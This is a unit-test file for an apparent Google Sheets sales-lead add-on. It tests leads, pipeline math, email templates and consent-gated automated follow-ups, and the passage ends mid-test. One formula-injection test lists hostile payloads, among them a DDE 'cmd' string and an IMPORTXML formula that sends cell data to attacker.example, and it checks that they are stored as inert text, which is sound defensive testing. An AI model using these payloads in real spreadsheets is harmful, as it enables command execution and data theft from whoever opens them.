// Unit tests for LeadFlow: leads and IDs, stage changes, pipeline math, email templates and
// personalization, the follow-up queue and its trigger, and settings, through the Apps Script mock.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { fileURLToPath } from 'node:url';
import { createAddonRuntime } from '../tools/gas-mock/index.mjs';

const SRC = fileURLToPath(new URL('../src/', import.meta.url));

function newRuntime(options = {}) {
  const rt = createAddonRuntime(SRC, {
    spreadsheet: { name: 'Sales', sheets: { Notes: [['Pipeline notes']] } },
    timeZone: 'America/New_York',
    user: { email: 'rep@shop.example' },
    ...options,
  });
  assert.equal(rt.loadError, null);
  return rt;
}

const rowsOf = (rt, name) => {
  const [headers, ...rows] = rt.values(name);
  return rows.map(row => Object.fromEntries(headers.map((h, i) => [h, row[i]])));
};
const isDate = v => Object.prototype.toString.call(v) === '[object Date]';
const ANA = { firstName: 'Ana', lastName: 'Silva', email: 'ana@acme.example', company: 'Acme', jobTitle: 'CTO', source: 'Referral', stage: 'New', value: '12000', probability: '', phone: '+1 555 0100' };
const BEN = { firstName: 'Ben', lastName: 'Ode', email: 'ben@globex.example', company: 'Globex', source: 'Website', stage: 'Qualified', value: '5000' };

test('menu items open the sidebar on their tab; Help explains the add-on', () => {
  const rt = newRuntime();
  assert.deepEqual(
    rt.open('NONE').map(i => i.functionName),
    ['showSidebar', 'addNewLeadDialog', 'showPipelineView', 'emailTemplatesDialog', 'showSettings', 'showHelp']
  );
  const expected = { showSidebar: ['dashboard', 'no'], addNewLeadDialog: ['leads', 'yes'], showPipelineView: ['pipeline', 'no'], emailTemplatesDialog: ['email', 'no'], showSettings: ['settings', 'no'] };
  for (const [fn, [tab, newLead]] of Object.entries(expected)) {
    rt.call(fn);
    assert.match(rt.lastUi().html, new RegExp(`INITIAL_TAB = '${tab}'`));
    assert.match(rt.lastUi().html, new RegExp(`OPEN_NEW_LEAD = '${newLead}'`));
  }
  rt.call('showHelp');
  assert.match(rt.state.alerts.at(-1).prompt, /LeadFlow 1\.1\.0/);
  assert.match(rt.state.alerts.at(-1).prompt, /\{firstName\}/);
  assert.deepEqual(rt.sheetNames(), ['Notes']);
});

test('addLead stores a typed row with a readable ID, keeps text as text and logs the activity', () => {
  const rt = newRuntime();
  const result = rt.callFromClient('addLead', { ...ANA, expectedCloseDate: '2027-03-31', notes: '=HYPERLINK("https://x.example","x")', tags: '2024' });
  assert.notEqual(result, null, 'plain data for the sidebar');
  assert.equal(result.lead.id, 'LEAD-0001');
  assert.equal(result.lead.fullName, 'Ana Silva');
  assert.equal(result.lead.effectiveProbability, 20, 'New is the first of four open stages');
  const [row] = rowsOf(rt, 'Leads');
  assert.deepEqual(rt.values('Leads')[0].slice(0, 6), ['Lead ID', 'First Name', 'Last Name', 'Email', 'Phone', 'Company']);
  assert.equal(row['Lead ID'], 'LEAD-0001');
  assert.equal(row.Phone, '+1 555 0100', 'a phone number starting with + stays text');
  assert.equal(row.Notes, '=HYPERLINK("https://x.example","x")');
  assert.equal(row.Tags, '2024');
  assert.equal(row['Deal Value'], 12000);
  assert.equal(row['Probability (%)'], '');
  assert.equal(row.Owner, 'rep@shop.example');
  assert.ok(isDate(row.Created) && isDate(row['Last Activity']));
  assert.equal(row['Expected Close'].toISOString(), '2027-03-31T04:00:00.000Z');
  assert.deepEqual(rt.formulas('Leads'), []);
  const [activity] = rowsOf(rt, 'Activities');
  assert.deepEqual([activity['Activity ID'], activity['Lead ID'], activity.Type, activity.Description], ['ACT-00001', 'LEAD-0001', 'Lead Created', 'New lead added: Ana Silva (Acme)']);

  const invalid = [
    [{ email: 'x@y.example' }, /first or last name/],
    [{ firstName: 'X', email: 'not-an-email' }, /not a valid email/],
    [{ firstName: 'X', stage: 'Maybe' }, /Unknown stage "Maybe"/],
    [{ firstName: 'X', probability: '150' }, /0 to 100/],
    [{ firstName: 'X', value: '-5' }, /deal value/],
    [{ firstName: 'X', expectedCloseDate: '2027-02-30' }, /expected close date/],
    [{ firstName: 'Ana', email: 'ANA@acme.example' }, /already exists: Ana Silva \(LEAD-0001, New\)/],
  ];
  for (const [lead, message] of invalid) assert.throws(() => rt.call('addLead', lead), message);
  assert.equal(rowsOf(rt, 'Leads').length, 1);
});

test('formula injection: outside text in every free-text field is stored as text and read back unchanged', () => {
  const rt = newRuntime();
  const payloads = ['=1+1', '+cmd|\'/c calc\'!A0', '-2+3', '@SUM(1,1)', '  =IMPORTXML("https://attacker.example/?x="&A1,"//a")'];
  payloads.forEach((payload, index) => {
    rt.call('addLead', { firstName: payload, lastName: 'L' + index, email: 'p' + index + '@x.example', company: payload, jobTitle: payload, source: payload, notes: payload, tags: payload, owner: payload });
  });
  rt.call('saveEmailTemplate', { stage: 'New', name: payloads[0], subject: payloads[1], body: payloads[2] + ' {firstName}', delayHours: '0' });
  assert.deepEqual(rt.formulas('Leads'), []);
  assert.deepEqual(rt.formulas('Email Templates'), []);
  assert.deepEqual(rt.formulas('Activities'), [], 'activity descriptions quote the lead names');
  const leads = rowsOf(rt, 'Leads');
  payloads.forEach((payload, index) => {
    assert.equal(leads[index]['First Name'], payload.trim() === payload ? payload : payload.trim());
    assert.equal(leads[index].Notes, payload.trim());
    assert.equal(leads[index].Company, payload.trim());
  });
  assert.equal(rowsOf(rt, 'Email Templates')[0].Subject, payloads[1]);
  assert.equal(rowsOf(rt, 'Email Templates')[0].Body, payloads[2] + ' {firstName}');
});

test('IDs: sequential, one above the highest after deletions, legacy IDs kept, hand-typed rows get one', () => {
  const rt = newRuntime({
    spreadsheet: {
      name: 'Old',
      sheets: {
        Leads: [
          ['id', 'firstName', 'lastName', 'email', 'phone', 'company', 'jobTitle', 'leadSource', 'stage', 'value', 'probability', 'expectedCloseDate', 'notes', 'assignedTo', 'createdDate', 'lastActivity', 'tags'],
          ['LEAD_1717000000000_ab12c', 'Old', 'Lead', 'old@x.example', '', 'Initech', '', 'Website', 'Proposal', 3000, 50, '', '', 'boss@shop.example', '2024-06-01T14:00:00.000Z', '2024-06-02T14:00:00.000Z', ''],
          ['LEAD-0007', 'Seven', 'Lead', '', '', '', '', '', 'New', 100, '', '', '', '', '', '', ''],
          ['', 'Typed', 'ByHand', 'hand@x.example', '', '', '', '', '', '', '', '', '', '', '', '', ''],
        ],
      },
    },
  });
  const { leads } = rt.callFromClient('getLeads', {});
  const typed = leads.find(l => l.firstName === 'Typed');
  assert.equal(typed.id, 'LEAD-0008', 'a row typed without an ID gets the next one');
  assert.equal(typed.stage, 'New', 'and counts as the first stage');
  assert.equal(rowsOf(rt, 'Leads')[2].id, 'LEAD-0008');
  const old = leads.find(l => l.firstName === 'Old');
  assert.deepEqual([old.id, old.created, old.owner, old.probability], ['LEAD_1717000000000_ab12c', '2024-06-01 10:00', 'boss@shop.example', 50]);
  assert.equal(rt.callFromClient('addLead', BEN).lead.id, 'LEAD-0009');
  assert.equal(rt.values('Leads')[0].at(-1), 'Closed', 'the v1.0 sheet gains the new column');
});

test('updateLead changes only what was sent, logs old and new values, and handles stage moves', () => {
  const rt = newRuntime();
  const { lead } = rt.callFromClient('addLead', ANA);
  const updated = rt.callFromClient('updateLead', lead.id, { value: '15000', jobTitle: 'CEO' });
  assert.deepEqual(updated.changes, ['Job Title: CTO → CEO', 'Deal Value: 12000 → 15000']);
  assert.equal(updated.lead.company, 'Acme', 'fields left out keep their value');
  assert.equal(rt.callFromClient('updateLead', lead.id, { value: '15000' }).message, 'Nothing changed.');

  const won = rt.callFromClient('updateLeadStage', lead.id, 'closed won');
  assert.equal(won.lead.stage, 'Closed Won');
  assert.match(won.lead.closedDate, /^\d{4}-\d{2}-\d{2}$/);
  assert.ok(isDate(rowsOf(rt, 'Leads')[0].Closed));
  const reopened = rt.callFromClient('updateLeadStage', lead.id, 'Negotiation');
  assert.equal(reopened.lead.closedDate, '', 'reopening clears the close date');
  rt.callFromClient('updateLead', lead.id, { expectedCloseDate: '2027-01-15' });
  assert.ok(isDate(rowsOf(rt, 'Leads')[0]['Expected Close']), 'dates are stored as dates, not text');

  const types = rowsOf(rt, 'Activities').map(a => a.Type);
  assert.deepEqual(types, ['Lead Created', 'Lead Updated', 'Lead Updated', 'Stage Changed', 'Lead Updated', 'Stage Changed', 'Lead Updated']);
  assert.equal(rowsOf(rt, 'Activities')[3].Description, 'Moved from New to Closed Won');
  assert.throws(() => rt.call('updateLead', 'LEAD-9999', { value: 1 }), /not found/);
  assert.throws(() => rt.call('updateLeadStage', lead.id, 'Somewhere'), /Unknown stage/);
});

test('pipeline math: open value, probability-weighted forecast, win rate, deal size and sales cycle', () => {
  const rt = newRuntime({
    spreadsheet: {
      name: 'Deals',
      sheets: {
        Leads: [
          ['Lead ID', 'First Name', 'Stage', 'Deal Value', 'Probability (%)', 'Source', 'Owner', 'Created', 'Closed'],
          ['LEAD-0001', 'A', 'New', 10000, '', 'Website', 'ann@x.example', '2024-01-01', ''],
          ['LEAD-0002', 'B', 'Qualified', 5000, 90, 'Website', 'ann@x.example', '2024-01-01', ''],
          ['LEAD-0003', 'C', 'Negotiation', 2000, '', 'Referral', 'bob@x.example', '2024-01-01', ''],
          ['LEAD-0004', 'D', 'Closed Won', 8000, '', 'Referral', 'bob@x.example', '2024-01-01', '2024-01-11'],
          ['LEAD-0005', 'E', 'Closed Won', 4000, '', 'Website', 'ann@x.example', '2024-02-01', '2024-03-02'],
          ['LEAD-0006', 'F', 'Closed Lost', 9000, '', 'Cold Call', 'ann@x.example', '2024-01-01', '2024-01-05'],
          ['LEAD-0007', 'G', 'Discovery', 1000, '', 'Website', 'ann@x.example', '2024-01-01', ''],
        ],
      },
    },
  });
  const { analytics } = rt.callFromClient('generatePipelineAnalytics');
  // Open: 10000 + 5000 + 2000 + 1000 (Closed Won and Lost are not in the pipeline).
  assert.equal(analytics.pipelineValue, 18000);
  // Weighted: 10000 x 20% (New default) + 5000 x 90% + 2000 x 80% (Negotiation default) + 1000 x 0% (unknown stage).
  assert.equal(analytics.weightedPipelineValue, 8100);
  assert.deepEqual([analytics.openLeads, analytics.wonCount, analytics.lostCount, analytics.wonValue], [4, 2, 1, 12000]);
  assert.equal(analytics.winRate, 66.7, 'won / (won + lost)');
  assert.equal(analytics.averageDealSize, 6000);
  assert.equal(analytics.averageSalesCycleDays, 20, '(10 + 30) / 2 days from created to closed');
  assert.deepEqual(analytics.stages.map(s => [s.name, s.count, s.value]), [
    ['New', 1, 10000],
    ['Qualified', 1, 5000],
    ['Proposal', 0, 0],
    ['Negotiation', 1, 2000],
    ['Closed Won', 2, 12000],
    ['Closed Lost', 1, 9000],
    ['Discovery', 1, 1000],
  ]);
  assert.deepEqual(analytics.sources[0], { name: 'Website', count: 4, won: 1 });
  assert.deepEqual(analytics.owners.map(o => [o.name, o.open, o.won, o.wonValue]), [
    ['bob@x.example', 1, 1, 8000],
    ['ann@x.example', 3, 1, 4000],
  ]);
  const empty = newRuntime().callFromClient('generatePipelineAnalytics').analytics;
  assert.deepEqual([empty.totalLeads, empty.winRate, empty.averageSalesCycleDays], [0, null, null]);
});

test('templates: one per stage in the Email Templates sheet, placeholders checked, long bodies, edit and delete', () => {
  const rt = newRuntime();
  const body = 'Hi {firstName|there},\n\n' + 'Thanks for talking to us about {company}. '.repeat(400) + '\n\nBest, {owner}';
  rt.callFromClient('saveEmailTemplate', { stage: 'qualified', name: 'Intro', subject: 'Next steps for {company}', body, delayHours: '48' });
  rt.callFromClient('saveEmailTemplate', { stage: 'Proposal', name: 'Proposal', subject: 'Your proposal, {firstName}', body: 'See attached, {fullName}.', delayHours: '0' });
  const setup = rt.callFromClient('getEmailSetup');
  assert.deepEqual(setup.templates.map(t => [t.stage, t.name, t.delayHours]), [['Qualified', 'Intro', 48], ['Proposal', 'Proposal', 0]]);
  assert.equal(setup.templates[0].body.length, body.length, 'bodies longer than a document property (9 KB) are kept');
  rt.callFromClient('saveEmailTemplate', { stage: 'Qualified', name: 'Intro v2', subject: 'Hello {firstName}', body: 'Short', delayHours: '24' });
  assert.deepEqual(rowsOf(rt, 'Email Templates').map(r => [r.Stage, r['Template Name'], r.Subject]), [['Qualified', 'Intro v2', 'Hello {firstName}'], ['Proposal', 'Proposal', 'Your proposal, {firstName}']]);

  assert.throws(() => rt.call('saveEmailTemplate', { stage: 'New', subject: 'Hi {first_name}', body: 'Hello {Company} {nickname}' }), /Unknown placeholders \{first_name\}, \{nickname\}/);
  assert.throws(() => rt.call('saveEmailTemplate', { stage: 'Nowhere', subject: 'x', body: 'y' }), /Choose the stage/);
  assert.throws(() => rt.call('saveEmailTemplate', { stage: 'New', subject: '', body: 'y' }), /subject and a message/);
  assert.throws(() => rt.call('saveEmailTemplate', { stage: 'New', subject: 'x', body: 'y', delayHours: '1000' }), /0 to 720/);

  rt.callFromClient('deleteEmailTemplate', 'proposal');
  assert.deepEqual(rowsOf(rt, 'Email Templates').map(r => r.Stage), ['Qualified']);
  assert.throws(() => rt.call('deleteEmailTemplate', 'Proposal'), /no template/);
});

test('personalization fills every placeholder, uses fallbacks and formats the deal value', () => {
  const rt = newRuntime();
  rt.call('saveLeadFlowSettings', { currency: 'EUR' });
  rt.call('saveEmailTemplate', {
    stage: 'New',
    name: 'Welcome',
    subject: '{firstName}, welcome to {company|our club}!',
    body: 'Hi {firstName|there}, {FIRSTNAME} again.\n{fullName} · {jobTitle|no title} · {email} · {stage} · {source} · {value} · {owner} · {phone}',
  });
  const ana = rt.callFromClient('addLead', { ...ANA, value: '1234.5' }).lead;
  const preview = rt.callFromClient('previewLeadEmail', ana.id, 'New');
  assert.equal(preview.subject, 'Ana, welcome to Acme!');
  assert.equal(preview.body, 'Hi Ana, Ana again.\nAna Silva · CTO · ana@acme.example · New · Referral · €1,234.50 · rep@shop.example · +1 555 0100');
  const bare = rt.callFromClient('addLead', { lastName: 'Okafor' }).lead;
  const fallback = rt.callFromClient('previewLeadEmail', bare.id, 'New');
  assert.equal(fallback.subject, ', welcome to our club!');
  assert.match(fallback.body, /^Hi there, {2}again\.\nOkafor · no title · {2}· New · {2}· {2}· rep@shop\.example · $/);
  assert.throws(() => rt.call('previewLeadEmail', ana.id, 'Proposal'), /no email template for "Proposal"/);
});

test('automatic follow-ups: one trigger per spreadsheet, valid intervals only, needs a template, a lead and a confirmation', () => {
  const rt = newRuntime();
  const on = (extra = {}) => rt.call('setupAutomatedFollowUps', { enabled: true, confirmAutomatedSending: true, checkInterval: 1, ...extra });
  assert.throws(() => on(), /at least one email template/);
  rt.call('saveEmailTemplate', { stage: 'Qualified', subject: 'Hi {firstName}', body: 'Hello' });
  assert.throws(() => on(), /No valid lead email addresses to approve/);
  rt.call('addLead', ANA);
  assert.throws(() => on({ checkInterval: 3 }), /1, 2, 4, 6, 8 or 12 hours/);
  assert.throws(() => rt.call('setupAutomatedFollowUps', { enabled: true, checkInterval: 1 }), /not confirmed/);
  assert.equal(rt.state.triggers.length, 0, 'an unconfirmed request creates nothing');
  const result = rt.callFromClient('setupAutomatedFollowUps', { enabled: true, confirmAutomatedSending: true, checkInterval: 4 });
  assert.deepEqual(result.automation, { enabled: true, queueEmails: true, checkInterval: 4, owner: 'rep@shop.example', runsForYou: true, authorized: true, enabledBy: 'rep@shop.example', approvedCount: 1, maxPerRun: 25, hardCapPerRun: 50 });
  assert.match(result.message, /1 approved address \(at most 25 emails per run\)/);
  assert.equal(rt.state.triggers.length, 1);
  assert.equal(rt.state.triggers[0].getHandlerFunction(), 'sendScheduledEmails');
  on();
  assert.equal(rt.state.triggers.length, 1, 'turning it on again replaces the trigger');
  assert.equal(rt.callFromClient('getLeadFlowSettings').checkInterval, 1);
  const off = rt.callFromClient('setupAutomatedFollowUps', { enabled: false });
  assert.equal(off.automation.enabled, false);
  assert.equal(off.automation.authorized, false, 'turning off withdraws the approval');
  assert.equal(rt.state.triggers.length, 0);
  // Saving other settings cannot switch automation on without a trigger.
  rt.call('saveLeadFlowSettings', { autoEmailEnabled: true, stages: 'Lead\nDemo' });
  assert.equal(rt.callFromClient('getLeadFlowSettings').autoEmailEnabled, false);
  assert.equal(rt.state.triggers.length, 0);
});

test('queue-only mode (the owner\'s Settings checkbox): follow-ups are queued but nothing is sent until sending is turned on', () => {
  const rt = newRuntime();
  rt.call('saveEmailTemplate', { stage: 'New', subject: 'Hi {firstName}', body: 'Hello', delayHours: '0' });
  const saved = rt.callFromClient('saveLeadFlowSettings', { queueEmails: true });
  assert.equal(saved.settings.queueEmails, true);
  assert.equal(saved.settings.autoEmailEnabled, false, 'the checkbox cannot switch sending on');
  assert.equal(rt.state.triggers.length, 0);
  rt.call('addLead', ANA);
  assert.deepEqual(rowsOf(rt, 'Email Queue').map(q => q.Status), ['Scheduled']);
  assert.throws(() => rt.call('sendDueEmailsNow'), /Turn on automatic follow-ups first/);
  assert.equal(rt.state.emails.length, 0);
  assert.equal(rt.callFromClient('getEmailSetup').automation.queueEmails, true);
  // Sending turned on: the queued email goes out to the approved address.
  rt.call('setupAutomatedFollowUps', { enabled: true, confirmAutomatedSending: true, checkInterval: 1 });
  assert.equal(rt.call('sendDueEmailsNow').sent, 1);
  // A settings value written by the owner's version (autoEmailEnabled meant "queue") still reads as queue-only.
  const legacy = newRuntime();
  legacy.eval(`PropertiesService.getDocumentProperties().setProperty('LF_settings', JSON.stringify({ autoEmailEnabled: true }))`);
  const status = legacy.callFromClient('getLeadFlowSettings');
  assert.deepEqual([status.queueEmails, status.autoEmailEnabled], [true, false]);
  legacy.call('saveLeadFlowSettings', { queueEmails: false });
  assert.equal(legacy.callFromClient('getLeadFlowSettings').queueEmails, false);
});

test('the opt-in is stored per account and spreadsheet in User Properties; many addresses are chunked; the cap is limited to 50', () => {
  const rt = newRuntime();
  rt.call('saveEmailTemplate', { stage: 'New', subject: 'Hi', body: 'Hello', delayHours: '0' });
  const rows = [['Lead ID', 'First Name', 'Last Name', 'Email', 'Stage']];
  for (let i = 1; i <= 1200; i++) rows.push(['LEAD-' + String(i).padStart(4, '0'), 'Lead', 'N' + i, 'person.number' + i + '@example-company.test', 'New']);
  rt.setValues('Leads', rows);
  const result = rt.callFromClient('setupAutomatedFollowUps', { enabled: true, confirmAutomatedSending: true, checkInterval: 1, maxPerRun: 500 });
  assert.equal(result.automation.approvedCount, 1200);
  assert.equal(result.automation.maxPerRun, 50, 'the hard ceiling is 50 per run');
  const user = [...rt.state.properties.user.entries()];
  assert.ok(user.length > 3, 'about 40 KB of addresses does not fit in one 9 KB property');
  assert.ok(user.every(([, value]) => value.length <= 9000), 'every property value stays under the 9 KB limit');
  assert.ok(user.every(([key]) => key.startsWith('LF_autoSendAuthorization_')));
  assert.equal([...rt.state.properties.document.keys()].filter(key => /autoSend/i.test(key)).length, 0, 'not in Document Properties, where any editor could change it');
  rt.call('setupAutomatedFollowUps', { enabled: false });
  assert.equal(rt.state.properties.user.size, 0, 'turning off removes every chunk');
});

test('stage changes queue personalized emails; leaving the stage cancels them; new leads get the first stage email', () => {
  const rt = newRuntime();
  rt.call('saveEmailTemplate', { stage: 'New', name: 'Welcome', subject: 'Welcome {firstName}', body: 'Hi {firstName}, thanks for contacting us.', delayHours: '0' });
  rt.call('saveEmailTemplate', { stage: 'Qualified', name: 'Intro', subject: 'Next steps for {company}', body: 'Hi {firstName}, here is what happens next.', delayHours: '24' });
  rt.call('addLead', { firstName: 'Quiet', email: 'quiet@x.example' });
  assert.ok(!rt.sheetNames().includes('Email Queue'), 'nothing is queued while automation is off');
  rt.call('setupAutomatedFollowUps', { enabled: true, confirmAutomatedSending: true, checkInterval: 1 });

  const added = rt.callFromClient('addLead', ANA);
  assert.equal(added.emailScheduled, true);
  const ben = rt.callFromClient('addLead', { ...BEN, stage: 'New' }).lead;
  const moved = rt.callFromClient('updateLeadStage', ben.id, 'Qualified');
  assert.equal(moved.emailScheduled, true);
  assert.match(moved.message, /Qualified email is scheduled/);

  const queue = rowsOf(rt, 'Email Queue');
  assert.ok(queue.every(q => q['Queued By'] === 'rep@shop.example'), 'who queued each email is recorded');
  assert.deepEqual(queue.map(q => [q['Email ID'], q['Lead ID'], q.To, q.Subject, q.Stage, q.Status]), [
    ['MAIL-00001', 'LEAD-0002', 'ana@acme.example', 'Welcome Ana', 'New', 'Scheduled'],
    ['MAIL-00002', 'LEAD-0003', 'ben@globex.example', 'Welcome Ben', 'New', 'Cancelled'],
    ['MAIL-00003', 'LEAD-0003', 'ben@globex.example', 'Next steps for Globex', 'Qualified', 'Scheduled'],
  ]);
  assert.equal(queue[1].Note, 'Lead moved to Qualified');
  assert.equal(queue[2].Body, 'Hi Ben, here is what happens next.');
  const delay = queue[2]['Send After'].getTime() - Date.now();
  assert.ok(delay > 23.9 * 3600000 && delay <= 24 * 3600000, 'sent 24 hours later');
  assert.ok(rowsOf(rt, 'Activities').some(a => a.Type === 'Email Scheduled' && a['Lead ID'] === 'LEAD-0003'));
});

test('the scheduled run sends due emails with MailApp, skips moved leads and bad addresses, and respects the quota', () => {
  const rt = newRuntime({ mailQuota: 2 });
  rt.call('saveLeadFlowSettings', { senderName: 'Shop Sales' });
  rt.call('saveEmailTemplate', { stage: 'New', subject: 'Welcome {firstName}', body: 'Hi {firstName}', delayHours: '0' });
  const ana = rt.callFromClient('addLead', ANA).lead;
  rt.callFromClient('addLead', { ...BEN, stage: 'New' });
  rt.callFromClient('addLead', { firstName: 'Cy', email: 'cy@initech.example' });
  rt.callFromClient('addLead', { firstName: 'Di', email: 'di@umbrella.example' });
  rt.call('setupAutomatedFollowUps', { enabled: true, confirmAutomatedSending: true, checkInterval: 1 });
  // Queue one email per lead: leave the stage and come back (there is no template for Qualified).
  ['LEAD-0001', 'LEAD-0002', 'LEAD-0003', 'LEAD-0004'].forEach(id => {
    rt.call('updateLead', id, { stage: 'Qualified' });
    rt.call('updateLead', id, { stage: 'New' });
  });
  assert.equal(rowsOf(rt, 'Email Queue').length, 4);
  // Ben moves on before his email is due (simulated: edit the stage in the sheet), Ana's address changes
  // to one that was approved too (the approved list is by address, so approve it first).
  const leadsHeader = rt.values('Leads')[0];
  rt.eval(`SpreadsheetApp.getActive().getSheetByName('Leads').getRange(3, ${leadsHeader.indexOf('Stage') + 1}).setValue('Closed Lost')`);
  rt.eval(`SpreadsheetApp.getActive().getSheetByName('Leads').getRange(2, ${leadsHeader.indexOf('Email') + 1}).setValue('ana.silva@acme.example')`);
  rt.call('refreshApprovedRecipients', true);

  const result = rt.call('sendScheduledEmails', { triggerUid: 'trigger-1' });
  assert.deepEqual({ ...result }, { sent: 2, failed: 0, cancelled: 1, held: 0, waiting: 1 });
  assert.deepEqual(rt.state.emails.map(m => [m.service, m.to, m.subject, m.name]), [
    ['MailApp', 'ana.silva@acme.example', 'Welcome Ana', 'Shop Sales'],
    ['MailApp', 'cy@initech.example', 'Welcome Cy', 'Shop Sales'],
  ]);
  const queue = rowsOf(rt, 'Email Queue');
  assert.deepEqual(queue.map(q => q.Status), ['Sent', 'Cancelled', 'Sent', 'Scheduled']);
  assert.match(queue[1].Note, /moved to Closed Lost/);
  assert.match(queue[3].Note, /quota/);
  assert.equal(queue[0].To, 'ana.silva@acme.example');
  assert.ok(isDate(queue[0]['Sent At']));
  const sentActivity = rowsOf(rt, 'Activities').find(a => a.Type === 'Email Sent' && a['Lead ID'] === ana.id);
  assert.match(sentActivity.Description, /queued by rep@shop\.example, authorized by rep@shop\.example/);

  // Turned off elsewhere: the trigger does nothing, removes itself and withdraws its authorization.
  rt.eval(`PropertiesService.getDocumentProperties().setProperty('LF_settings', JSON.stringify(Object.assign(JSON.parse(PropertiesService.getDocumentProperties().getProperty('LF_settings')), { autoSend: false })))`);
  const idle = rt.call('sendScheduledEmails', {});
  assert.equal(idle.sent, 0);
  assert.equal(rt.state.triggers.length, 0);
  assert.equal(rt.state.properties.user.size, 0);
});

test('automated sending only reaches approved addresses: others are held, then released when approved', () => {
  const rt = newRuntime();
  rt.call('saveEmailTemplate', { stage: 'New', subject: 'Welcome {firstName}', body: 'Hi {firstName}', delayHours: '0' });
  rt.call('addLead', ANA);
  rt.call('setupAutomatedFollowUps', { enabled: true, confirmAutomatedSending: true, checkInterval: 1 });
  const added = rt.callFromClient('addLead', { firstName: 'Late', email: 'Late@Newco.example' });
  assert.equal(added.emailScheduled, true, 'queued even though the address is not approved yet');
  // Another editor hand-edits an existing lead's address to an outside one: also not approved.
  const emailColumn = rt.values('Leads')[0].indexOf('Email') + 1;
  rt.eval(`SpreadsheetApp.getActive().getSheetByName('Leads').getRange(2, ${emailColumn}).setValue('victim@elsewhere.example')`);
  rt.call('updateLead', 'LEAD-0001', { stage: 'Qualified' });
  rt.call('updateLead', 'LEAD-0001', { stage: 'New' });

  let status = rt.call('sendDueEmailsNow');
  assert.deepEqual({ ...status }, { sent: 0, failed: 0, cancelled: 0, held: 2, waiting: 0 });
  assert.equal(rt.state.emails.length, 0, 'nothing was sent to an address that was not approved');
  assert.deepEqual(rowsOf(rt, 'Email Queue').map(q => q.Status), ['Held', 'Held']);
  assert.match(rowsOf(rt, 'Email Queue')[0].Note, /not on the approved list/);
  assert.ok(rowsOf(rt, 'Activities').some(a => a.Type === 'Email Held' && /late@newco\.example/i.test(a.Description)));
  assert.equal(rt.callFromClient('getEmailSetup').queue.held, 2);

  assert.throws(() => rt.call('refreshApprovedRecipients', false), /not confirmed/);
  const refreshed = rt.callFromClient('refreshApprovedRecipients', true);
  assert.equal(refreshed.released, 2);
  assert.equal(refreshed.approvedCount, 2);
  assert.deepEqual(rowsOf(rt, 'Email Queue').map(q => q.Status), ['Scheduled', 'Scheduled']);
  status = rt.call('sendDueEmailsNow');
  assert.equal(status.sent, 2);
  assert.deepEqual(rt.state.emails.map(m => m.to).sort(), ['Late@Newco.example', 'victim@elsewhere.example'].sort());
});

test('a run sends at most the per-run cap; the rest waits for the next run', () => {
  const rt = newRuntime();
  rt.call('saveEmailTemplate', { stage: 'New', subject: 'Hi {firstName}', body: 'Hello', delayHours: '0' });
  for (const n of [1, 2, 3, 4]) rt.call('addLead', { firstName: 'P' + n, email: 'p' + n + '@co.example' });
  const on = rt.callFromClient('setupAutomatedFollowUps', { enabled: true, confirmAutomatedSending: true, checkInterval: 1, maxPerRun: 3 });
  assert.equal(on.automation.maxPerRun, 3);
  for (const n of [1, 2, 3, 4]) {
    rt.call('updateLead', 'LEAD-000' + n, { stage: 'Qualified' });
    rt.call('updateLead', 'LEAD-000' + n, { stage: 'New' });
  }
  assert.deepEqual({ ...rt.call('sendScheduledEmails', {}) }, { sent: 3, failed: 0, cancelled: 0, held: 0, waiting: 1 });
  assert.match(rowsOf(rt, 'Email Queue')[3].Note, /maximum of 3/);
  assert.deepEqual({ ...rt.call('sendScheduledEmails', {}) }, { sent: 1, failed: 0, cancelled: 0, held: 0, waiting: 0 });
});

test('nothing is sent without the opt-in of the account that runs the trigger or the button', () => {
  const rt = newRuntime();
  rt.call('saveEmailTemplate', { stage: 'New', subject: 'Hi', body: 'Hello', delayHours: '0' });
  rt.call('addLead', ANA);
  rt.call('setupAutomatedFollowUps', { enabled: true, confirmAutomatedSending: true, checkInterval: 1 });
  rt.call('updateLead', 'LEAD-0001', { stage: 'Qualified' });
  rt.call('updateLead', 'LEAD-0001', { stage: 'New' });
  // The authorization belongs to the person who gave it: another account (or a forged settings flag) has none.
  rt.state.properties.user.clear();
  const idle = rt.call('sendScheduledEmails', {});
  assert.equal(idle.sent, 0);
  assert.match(idle.error, /not authorized/);
  assert.throws(() => rt.call('sendDueEmailsNow'), /Turn on automatic follow-ups first/);
  assert.throws(() => rt.call('refreshApprovedRecipients', true), /not enabled on this account/);
  assert.equal(rt.state.emails.length, 0);
  assert.equal(rowsOf(rt, 'Email Queue')[0].Status, 'Scheduled');
});

test('a lead without a valid address fails in the queue; sending to a lead by hand works and is logged', () => {
  const rt = newRuntime();
  rt.call('saveEmailTemplate', { stage: 'New', subject: 'Welcome {firstName}', body: 'Hi {firstName}', delayHours: '0' });
  rt.call('addLead', { firstName: 'Seed', email: 'seed@x.example' });
  rt.call('setupAutomatedFollowUps', { enabled: true, confirmAutomatedSending: true, checkInterval: 1 });
  const ana = rt.callFromClient('addLead', ANA).lead;
  rt.call('refreshApprovedRecipients', true);
  const emailColumn = rt.values('Leads')[0].indexOf('Email') + 1;
  rt.eval(`SpreadsheetApp.getActive().getSheetByName('Leads').getRange(3, ${emailColumn}).setValue('ana(at)acme')`);
  assert.equal(rt.call('sendDueEmailsNow').failed, 1);
  assert.equal(rowsOf(rt, 'Email Queue')[0].Status, 'Failed');
  assert.equal(rt.state.emails.length, 0);
  assert.throws(() => rt.call('sendLeadEmail', ana.id, 'Hi', 'Hello'), /no valid email/);

  rt.call('updateLead', ana.id, { email: 'ana@acme.example' });
  const sent = rt.callFromClient('sendLeadEmail', ana.id, 'Quick question, {firstName}', 'Hi {firstName|there}, do you have 10 minutes this week?');
  assert.equal(sent.to, 'ana@acme.example');
  assert.deepEqual([rt.state.emails[0].service, rt.state.emails[0].subject, rt.state.emails[0].body], ['MailApp', 'Quick question, Ana', 'Hi Ana, do you have 10 minutes this week?']);
  assert.throws(() => rt.call('sendLeadEmail', ana.id, 'Hi {nickname}', 'x'), /Unknown placeholder/);
  const history = rt.callFromClient('getLeadActivities', ana.id).activities;
  assert.equal(history[0].type, 'Email Sent');
  assert.match(history[0].description, /"Quick question, Ana" sent to ana@acme\.example/);
});

test('settings: stages, sources, currency and sender name are validated, stored and used', () => {
  const rt = newRuntime();
  const saved = rt.callFromClient('saveLeadFlowSettings', { stages: 'Lead\nDemo\n\nDemo\nClosed Won\nContract', sources: 'Partner\nEvent', currency: 'gbp', senderName: 'Shop Sales' });
  assert.deepEqual(saved.settings.stages, ['Lead', 'Demo', 'Contract']);
